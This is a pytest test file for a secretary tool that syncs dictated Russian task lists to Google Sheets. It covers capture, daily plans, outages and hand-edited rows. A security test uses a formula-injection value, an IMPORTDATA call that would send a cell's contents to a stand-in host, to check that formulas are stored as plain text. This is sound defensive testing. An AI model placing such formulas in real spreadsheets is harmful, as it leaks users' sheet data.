"""Secretary loop: S2-S7, S12, S13, the sheet rules, and the failure cases found in review."""
from datetime import date, datetime, timedelta

import pytest

from secretary_tools.sheets import (IDEAS_TAB, LAYOUT, TASK_HEADERS, TASKS_TAB, GoogleWorkbook, MemoryWorkbook,
                                    _SHEETS_EPOCH, parse_date, parse_datetime, parse_time)
from secretary_tools.tasks.model import Task
from secretary_tools.tasks.store import TaskError, TaskStore

# one dictated message with seven items (made-up; shaped like a real owner's list)
SEVEN = [
    "Заказать стаканчики и сахар с логотипом",
    "Заехать за полотенцами",
    "Корт: посмотреть и оплатить",
    "Рассчитать сотрудников",
    "Подготовиться к встрече с арендодателем",
    "Созвониться с поставщиком косметики, попросить тестеры",
    "Узнать про скидку и сроки доставки",
]


def rows(wb) -> dict:
    return {r[0]: r for r in wb.tabs[TASKS_TAB][1:]}


# ------------------------------------------------------------------ layout and capture

def test_layout_created_on_first_use(store, wb):
    store.sync()
    for tab, headers in LAYOUT.items():
        assert wb.tabs[tab][0] == headers
    assert "_meta" in wb.tabs


def test_one_message_seven_tasks(store, wb):
    saved = store.add_tasks([{"text": t} for t in SEVEN], source="voice", source_message="...")
    assert [t.id for t in saved] == [f"T-{i:04d}" for i in range(1, 8)]
    sheet = wb.tabs[TASKS_TAB]
    assert len(sheet) == 8 and sheet[0] == TASK_HEADERS
    # default due date is today (S6), status open, source voice; dates are real dates in the sheet
    assert all(r[3] == "открыта" and parse_date(r[4]) == date(2026, 12, 1) and r[10] == "голос" for r in sheet[1:])
    assert isinstance(sheet[1][4], int)
    # one batch, not one round trip per task: layout, read, append, read back
    assert wb.calls <= 5


def test_bad_date_is_an_error_not_today(store):
    with pytest.raises(TaskError, match="cannot read date"):
        store.add_tasks([{"text": "хорошая"}, {"text": "плохая", "due_date": "как-нибудь потом"}])
    assert store.all_local() == []  # nothing half-saved


def test_time_accepts_bare_hour(store):
    (t,) = store.add_tasks([{"text": "звонок", "due_time": "15"}])
    assert t.due_time == "15:00"


def test_move_counts_and_status(store, wb):
    (t,) = store.add_tasks([{"text": "Встреча с арендодателем", "due_time": "15:00"}])
    t = store.update_task(t.id, due_date="2026-12-04")
    assert t.status == "moved" and t.moves == 1 and t.first_due == date(2026, 12, 1)
    row = wb.tabs[TASKS_TAB][1]
    assert row[3] == "перенесена" and row[8] == 1 and parse_date(row[7]) == date(2026, 12, 1)
    assert parse_time(row[5]) == "15:00"


def test_moved_needs_a_date(store):
    (t,) = store.add_tasks([{"text": "A"}])
    with pytest.raises(TaskError, match="due_date"):
        store.update_task(t.id, status="moved")
    assert store.find("A")[0].status == "open"


def test_correction_is_not_a_move(store):
    (t,) = store.add_tasks([{"text": "Позвонить", "due_date": "2026-12-02"}])
    t = store.update_task(t.id, due_date="2026-12-03", corrected=True)
    assert t.moves == 0 and t.status == "open" and t.corrected and t.first_due == date(2026, 12, 3)


def test_done_and_reopen(store):
    (t,) = store.add_tasks([{"text": "Оплатить корт"}])
    t = store.update_task(t.id, status="done")
    assert t.closed == date(2026, 12, 1)
    t = store.update_task(t.id, status="open")
    assert t.closed is None and t.status == "open"


def test_waiting_items_shown_when_due(store, cfg):
    store.add_tasks([{"text": "Прислать договор", "person": "Дима", "status": "waiting",
                      "due_date": "2026-12-02"}])
    assert store.day_plan()["owed_to_me"] == []
    cfg.set(2026, 12, 2, 9, 0)
    plan = store.day_plan()
    assert plan["owed_to_me"][0]["person"] == "Дима"


# ------------------------------------------------------------------ morning, evening, week

def test_unanswered_items_roll_to_tomorrow(store, cfg):
    a, b = store.add_tasks([{"text": "A"}, {"text": "B"}])
    store.update_task(a.id, status="done")
    cfg.set(2026, 12, 2, 9, 0)
    plan = store.day_plan()
    assert plan["auto_moved_ids"] == [b.id]
    assert plan["carried_over"][0]["id"] == b.id and plan["carried_over"][0]["status"] == "moved"


def test_looking_at_another_day_changes_nothing(store, cfg):
    (t,) = store.add_tasks([{"text": "сегодняшняя"}])
    store.add_tasks([{"text": "завтрашняя", "due_date": "2026-12-02"}])
    tomorrow = store.day_plan(date(2026, 12, 2))
    assert [x["text"] for x in tomorrow["today"]] == ["завтрашняя"] and tomorrow["is_today"] is False
    assert tomorrow["auto_moved_ids"] == []
    store.day_plan(date(2026, 11, 20))  # a past day
    still = store.find("сегодняшняя")[0]
    assert (still.status, still.due_date, still.moves) == ("open", date(2026, 12, 1), 0)


def test_morning_order_and_numbers(store, cfg):
    store.add_tasks([{"text": "вчерашняя"}])
    cfg.set(2026, 12, 2, 9, 0)
    store.add_tasks([{"text": "без времени"}, {"text": "в 16", "due_time": "16:00"},
                     {"text": "в 11", "due_time": "11.00"},
                     {"text": "договор", "status": "waiting", "person": "Дима"}])
    p = store.day_plan()
    assert [(t["n"], t["text"]) for t in p["today"]] == [(1, "в 11"), (2, "в 16"), (3, "без времени")]
    assert [(t["n"], t["text"]) for t in p["carried_over"]] == [(4, "вчерашняя")]
    assert [(t["n"], t["text"]) for t in p["owed_to_me"]] == [(5, "договор")]
    assert p["weekday"] == 3


def test_evening_summary_shows_every_task_touched_today(store):
    a, b, c, d = store.add_tasks([{"text": x} for x in "ABCD"])
    store.update_task(a.id, status="done")
    store.update_task(b.id, status="dropped")
    store.update_task(d.id, due_date="2026-12-04")
    s = store.day_summary()
    assert [t["id"] for t in s["done"]] == [a.id]
    assert [t["id"] for t in s["dropped"]] == [b.id]
    assert [(t["n"], t["id"]) for t in s["not_done"]] == [(1, c.id)]
    assert [(t["id"], t["due_date"]) for t in s["moved_today"]] == [(d.id, "2026-12-04")]  # acceptance 3
    assert len(s["added_today"]) == 4 and s["weekday"] == 2


def test_numbers_stay_put_after_the_first_answer(store, cfg):
    """He answers the evening list in two messages. "2" must still be the second task."""
    a, b, c = store.add_tasks([{"text": "первая"}, {"text": "вторая"}, {"text": "третья"}])
    sent = store.day_summary()
    assert [(t["n"], t["text"]) for t in sent["not_done"]] == [(1, "первая"), (2, "вторая"), (3, "третья")]

    store.update_task(a.id, due_date="2026-12-02")       # "1 завтра"
    again = store.last_numbered_list()                    # then, in a new message: "2 снять"
    by_n = {t["n"]: t for t in again["items"]}
    assert by_n[2]["id"] == b.id and by_n[2]["text"] == "вторая"
    assert by_n[1]["status"] == "moved" and by_n[3]["id"] == c.id
    assert again["kind"] == "evening" and again["found"]

    # the same holds the next morning before the plan, and for the morning list after it
    cfg.set(2026, 12, 2, 8, 0)
    assert {t["n"]: t["id"] for t in store.last_numbered_list()["items"]}[2] == b.id
    store.add_tasks([{"text": "новая на сегодня"}])
    plan = store.day_plan()
    store.update_task(plan["today"][0]["id"], status="done")
    after = {t["n"]: t["id"] for t in store.last_numbered_list()["items"]}
    assert after == {t["n"]: t["id"] for g in ("today", "carried_over", "owed_to_me") for t in plan[g]}


def test_no_list_yet(store):
    assert store.last_numbered_list()["found"] is False


def test_weekly_digest_counts_match_store(store, cfg):
    cfg.set(2026, 11, 30, 10, 0)  # Monday
    a, b, c, d = store.add_tasks([{"text": x} for x in "ABCD"])
    store.add_tasks([{"text": "договор", "status": "waiting", "person": "Дима"}])
    store.update_task(a.id, status="done")
    store.update_task(b.id, status="dropped")
    store.update_task(c.id, due_date="2026-12-08")  # next week
    cfg.set(2026, 12, 6, 22, 0)  # Sunday evening
    w = store.week_digest()
    assert w["week_start"] == "2026-11-30"
    assert w["counts"] == {"done": 1, "moved_to_next_week": 1, "dropped": 1,
                           "still_open": 1, "waiting_on_others": 1}
    assert w["known_outcome_share"] == 0.75


# ------------------------------------------------------------------ never lose a capture

def test_google_down_keeps_capture_and_retries(store, wb):
    store.sync()
    wb.fail = True
    before = wb.calls
    saved = store.add_tasks([{"text": t} for t in SEVEN])
    assert len(saved) == 7 and store.sheet_status == "unreachable" and store.pending_outbox() == 7
    assert wb.calls - before == 1          # one failed attempt for the whole call, not one per task
    assert store.find("полотенцами")[0].id == saved[1].id   # still readable locally
    wb.fail = False
    assert store.sync() == "ok" and store.pending_outbox() == 0
    assert [r[0] for r in wb.tabs[TASKS_TAB][1:]] == [t.id for t in saved]


def test_google_down_from_the_very_first_call(cfg):
    """The outage is there when the server starts: no layout, no connection, nothing."""
    wb = MemoryWorkbook()
    wb.fail = True
    store = TaskStore(cfg, wb)
    (t,) = store.add_tasks([{"text": "не потерять"}])
    assert t.id == "T-0001" and store.pending_outbox() == 1
    t = store.update_task(t.id, status="done")             # updates work offline too
    assert t.status == "done"
    wb.fail = False
    assert store.sync() == "ok"
    assert rows(wb)["T-0001"][3] == "сделана"


def test_google_workbook_connects_lazily(tmp_path):
    wb = GoogleWorkbook("no-such-sheet", str(tmp_path / "missing-key.json"))  # must not raise or connect
    with pytest.raises(Exception):
        wb.read_all(TASKS_TAB)
    with pytest.raises(Exception):       # and it tries again next time instead of staying broken
        wb.ensure_layout()


def test_capture_is_on_disk_before_any_network_call(cfg, wb, monkeypatch):
    store = TaskStore(cfg, wb)
    monkeypatch.setattr(store, "sync", lambda: (_ for _ in ()).throw(RuntimeError("process killed mid-sync")))
    with pytest.raises(RuntimeError):
        store.add_tasks([{"text": "успел сохранить"}])
    reopened = TaskStore(cfg, wb)                          # the next process start
    assert [t.text for t in reopened.all_local()] == ["успел сохранить"]
    assert reopened.sync() == "ok" and rows(wb)["T-0001"][2] == "успел сохранить"


def test_local_store_reset_never_overwrites_a_sheet_row(cfg, wb, tmp_path):
    """Local DB lost or restored empty while the sheet already has T-0001..T-0003."""
    first = TaskStore(cfg, wb, db_path=tmp_path / "old.db")
    first.add_tasks([{"text": "старая 1"}, {"text": "старая 2"}, {"text": "старая 3"}])

    cfg.set(2026, 12, 5, 12, 0)
    fresh = TaskStore(cfg, wb, db_path=tmp_path / "new.db")
    (t,) = fresh.add_tasks([{"text": "новая после сброса"}])      # Google reachable
    assert t.id == "T-0004"
    assert rows(wb)["T-0001"][2] == "старая 1" and rows(wb)["T-0004"][2] == "новая после сброса"

    wb.fail = True                                               # and the double fault: reset + outage
    fresh2 = TaskStore(cfg, wb, db_path=tmp_path / "new2.db")
    a, b = fresh2.add_tasks([{"text": "офлайн 1"}, {"text": "офлайн 2"}])
    assert (a.id, b.id) == ("T-0001", "T-0002")                  # provisional: the sheet could not be read
    wb.fail = False
    assert fresh2.sync() == "ok"
    sheet = rows(wb)
    assert sheet["T-0001"][2] == "старая 1" and sheet["T-0002"][2] == "старая 2"
    assert sorted(r[2] for r in sheet.values() if "офлайн" in r[2]) == ["офлайн 1", "офлайн 2"]
    assert len(sheet) == 6
    assert {t.text: t.id for t in fresh2.find("офлайн")} == {"офлайн 1": "T-0005", "офлайн 2": "T-0006"}


# ------------------------------------------------------------------ the sheet is edited by hand

def test_hand_edit_in_sheet_is_picked_up_and_row_found_by_id(store, wb):
    a, b = store.add_tasks([{"text": "A"}, {"text": "B"}])
    # the owner sorts the sheet (B above A) and edits A's text by hand
    hdr, ra, rb = wb.tabs[TASKS_TAB]
    ra = list(ra)
    ra[2] = "A исправлено руками"
    wb.tabs[TASKS_TAB] = [hdr, rb, ra]
    t = store.update_task(a.id, status="done")
    assert t.text == "A исправлено руками"
    assert rows(wb)[a.id][3] == "сделана" and rows(wb)[b.id][3] == "открыта"
    assert len(wb.tabs[TASKS_TAB]) == 3  # no duplicate row


def test_one_odd_row_does_not_break_the_sync(store, wb):
    a, b = store.add_tasks([{"text": "A"}, {"text": "B"}])
    wb.tabs[TASKS_TAB][1][8] = "много"            # text typed into the move counter
    wb.tabs[TASKS_TAB][2][2] = "B поправлено"
    wb.tabs[TASKS_TAB].append(["", "", "строка без номера"])
    assert store.sync() == "ok"
    assert store.find("поправлено")[0].id == b.id and store.find("A")[0].moves == 0


def test_row_roundtrip_with_sheet_serials():
    # Google returns UNFORMATTED values: dates as serial numbers, time as a day fraction
    row = ["T-0009", 46357.5, "Встреча", "перенесена", 46357, 0.625, "Дима", 46356, 1, "", "голос", "да"]
    t = Task.from_row(row)
    assert t.due_date == date(2026, 12, 1) and t.first_due == date(2026, 11, 30)
    assert t.due_time == "15:00" and t.status == "moved" and t.corrected and t.source == "voice"


def test_serial_datetimes_never_drift_by_a_minute():
    for day in (date(2026, 12, 1), date(2027, 3, 28), date(2030, 7, 15)):
        base = (day - _SHEETS_EPOCH).days
        for minute in range(0, 1440, 7):
            want = datetime(day.year, day.month, day.day) + timedelta(minutes=minute)
            assert parse_datetime(base + minute / 1440) == want


# ------------------------------------------------------------------ security: text stays text

def test_formula_in_a_task_is_stored_as_text(store, wb):
    evil = '=IMPORTDATA("https://example.com/?" & A2)'
    (t,) = store.add_tasks([{"text": evil, "person": "+7 999 000-00-00"}])
    row = rows(wb)[t.id]
    assert row[2] == evil and row[6] == "+7 999 000-00-00"      # literal text in the sheet
    assert "#FORMULA!" not in row
    assert store.find("IMPORTDATA")[0].text == evil             # and it reads back unchanged

    t = store.update_task(t.id, text="@SUM(1+1)", person="-A1")
    assert rows(wb)[t.id][2] == "@SUM(1+1)" and rows(wb)[t.id][6] == "-A1"


def test_text_that_looks_like_a_date_or_number_stays_text(store, wb):
    a, b, c = store.add_tasks([{"text": "15:00"}, {"text": "2026-12-01"}, {"text": "12345"}])
    assert [rows(wb)[t.id][2] for t in (a, b, c)] == ["15:00", "2026-12-01", "12345"]


def test_the_test_double_really_models_formulas(wb):
    """Guards the tests above: a raw formula would be evaluated, and to_cell is what prevents it."""
    from secretary_tools.sheets import _as_sheets_stores, text, to_cell
    assert _as_sheets_stores("=1+1") == "#FORMULA!" and _as_sheets_stores("+A1") == "#FORMULA!"
    assert to_cell(text("=1+1")) == "'=1+1" and to_cell("=1+1") == "'=1+1"   # marked or not, it is escaped
    assert to_cell(text("обычный текст")) == "'обычный текст" and to_cell(text("")) == ""
    wb.ensure_layout()
    wb.append_rows(TASKS_TAB, [["T-0001", "", "=1+1"]])
    assert wb.tabs[TASKS_TAB][1][2] == "=1+1"


# ------------------------------------------------------------------ idea notes

def test_idea_note_is_kept_locally_and_copied_to_the_sheet(cfg, wb):
    local_only = TaskStore(cfg, None)
    assert local_only.save_idea("Идея", "выводы", "шаги") == {"saved": True, "in_sheet": False,
                                                              "sheet_status": "local-only"}
    assert local_only.stats()["ideas_not_in_sheet"] == 1

    with_sheet = TaskStore(cfg, wb)                      # the sheet is connected later
    wb.fail = True
    assert with_sheet.save_idea("=HYPERLINK(\"x\")", "ещё", "шаги")["in_sheet"] is False
    wb.fail = False
    with_sheet.sync()
    notes = wb.tabs[IDEAS_TAB][1:]
    assert [r[1] for r in notes] == ["Идея", '=HYPERLINK("x")'] and with_sheet.stats()["ideas_not_in_sheet"] == 0


def test_promise_without_deadline_gets_no_invented_date_and_stays_in_the_morning_plan(store, cfg):
    store.add_tasks([{"text": "скидка", "status": "waiting", "person": "Поставщик"},
                     {"text": "договор", "status": "waiting", "person": "Дима", "due_date": "2026-12-03"},
                     {"text": "позвонить"}])
    undated = [t for t in store.all_local() if t.text == "скидка"][0]
    assert undated.due_date is None and [t for t in store.all_local() if t.text == "позвонить"][0].due_date is not None
    assert [(i["text"], i["due_date"]) for i in store.day_plan()["owed_to_me"]] == [("скидка", None)]
    assert store.day_summary()["owed_to_me_due"] == []          # no deadline: not chased in the evening
    cfg.set(2026, 12, 4, 9, 0)
    plan = store.day_plan()
    assert [(i["text"], i["due_date"]) for i in plan["owed_to_me"]] == [("договор", "2026-12-03"), ("скидка", None)]
    store.update_task(undated.id, status="done")
    assert [i["text"] for i in store.day_plan()["owed_to_me"]] == ["договор"]


def test_voice_note_is_recognised_by_its_quotes():
    from secretary_tools.tasks.server import is_transcript
    assert is_transcript('"заказать расходники и позвонить"')
    assert is_transcript('[Replying to: "план на сегодня"]\n"первое сделал"')
    assert not is_transcript("заказать расходники") and not is_transcript("") and not is_transcript('""')
    assert not is_transcript('купить "Барбер" шампунь')
